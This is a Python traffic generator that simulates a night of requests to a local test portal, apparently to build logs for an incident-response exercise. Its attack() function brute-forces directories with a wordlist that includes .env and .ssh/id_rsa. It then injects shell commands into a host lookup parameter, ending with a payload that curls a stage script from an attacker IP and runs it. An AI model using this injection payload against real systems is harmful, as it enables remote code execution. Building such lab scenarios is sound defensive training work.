#!/usr/bin/env python3
"""Everybody who talks to the portal that night: customers, the help desk, the load
balancer's health check, the internet's usual background noise, and then one person.

All of it arrives through the load balancer, so on the wire every request comes from the
same address and the real client is in X-Forwarded-For. That is how it is on a real one.

    clients.py LEAD      LEAD is how many seconds of an ordinary night pass before the attack
"""
import http.client
import random
import sys
import threading
import time
import urllib.parse

PORTAL = ('127.0.0.1', 18080)
ATTACKER = '203.0.113.77'
LEAD = int(sys.argv[1]) if len(sys.argv) > 1 else 660
BROWSERS = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15',
            'Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0',
            'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1']
rng = random.Random(20270209)
PEOPLE = [('%s.%d' % (rng.choice(('198.51.100', '192.0.2')), rng.randrange(10, 140)), rng.choice(BROWSERS))
          for _ in range(14)]
SITE = 'https://portal.ridgeline.example/'


def get(path, client=None, agent='-', referer=None):
    headers = {'User-Agent': agent, 'Host': 'portal.ridgeline.example'}
    if client:
        headers['X-Forwarded-For'] = client
    if referer:
        headers['Referer'] = referer
    try:
        link = http.client.HTTPConnection(*PORTAL, timeout=30)
        link.request('GET', path, headers=headers)
        body = link.getresponse().read()
        link.close()
        return body
    except OSError:
        return b''


def customers(seed):
    mine = random.Random(seed)
    while True:
        client, agent = mine.choice(PEOPLE)
        get('/', client, agent)
        get('/static/portal.css', client, agent, SITE)
        for _ in range(mine.choice((0, 1, 1, 2))):
            time.sleep(mine.uniform(0.4, 1.5))
            get('/track?id=RL2027%07d' % mine.randrange(10**7), client, agent, SITE)
        time.sleep(mine.uniform(1.5, 5.0))


def health():
    while True:
        get('/status', None, 'ELB-HealthChecker/2.0')
        time.sleep(5)


def helpdesk():
    # The lookup tool being used the way it was meant to be: from the office, for a host name.
    for wait, host in ((45, 'fs01.ridgeline.example'), (150, 'portal01.ridgeline.example'),
                       (210, 'fs01'), (170, 'localhost')):
        time.sleep(wait)
        get('/tools/lookup?host=' + host, '192.0.2.150', BROWSERS[2], SITE + 'tools/')


def noise():
    # The internet's background: something that asks every web server the same four questions.
    time.sleep(LEAD * 0.4)
    for path in ('/', '/.env', '/wp-login.php', '/admin/'):
        get(path, '198.51.100.201', 'Mozilla/5.0 (compatible; InternetSurvey/2.1)')
        time.sleep(1.5)
    time.sleep(LEAD * 0.3)
    for path in ('/', '/robots.txt'):
        get(path, '192.0.2.222', 'Mozilla/5.0 (compatible; RidgeCrawl/1.0; +https://crawler.example/bot)')
        time.sleep(2)


def wordlist():
    base = ('admin login backup config console debug test old dev staging uploads files api portal '
            'static track status health metrics dump db shell cmd upload index web sitemap account '
            'register reset invoice invoices customers export report reports logs tmp temp private '
            'secret tools manager actuator swagger graphql server-status phpmyadmin cgi-bin').split()
    extra = ('.env .git/config .htaccess .ssh/id_rsa robots.txt favicon.ico wp-login.php crossdomain.xml '
             'tools/lookup tools/ping tools/whois api/v1/users admin/login admin/config user/login '
             '.well-known/security.txt static/app.js error.log access.log').split()
    words = []
    for word in base:
        words += [word, word + '.php', word + '.bak', word + '/']
    return sorted(set(words + extra))


def attack():
    time.sleep(LEAD)
    for word in wordlist():
        get('/' + word, ATTACKER, 'gobuster/3.6')
        time.sleep(0.03)
    time.sleep(11)
    for path in ('/robots.txt', '/tools/lookup', '/tools/lookup?host=localhost'):
        get(path, ATTACKER, 'curl/8.5.0')
        time.sleep(5)
    get('/tools/lookup?host=' + urllib.parse.quote('localhost;id'), ATTACKER, 'curl/8.5.0')
    time.sleep(8)
    payload = 'x;curl -s http://203.0.113.77:8000/stage.sh -o /tmp/.s;sh /tmp/.s'
    get('/tools/lookup?host=' + urllib.parse.quote(payload), ATTACKER, 'curl/8.5.0')


for work, argument in ((customers, (1,)), (customers, (2,)), (health, ()), (helpdesk, ()), (noise, ()), (attack, ())):
    threading.Thread(target=work, args=argument, daemon=True).start()
while True:
    time.sleep(1)
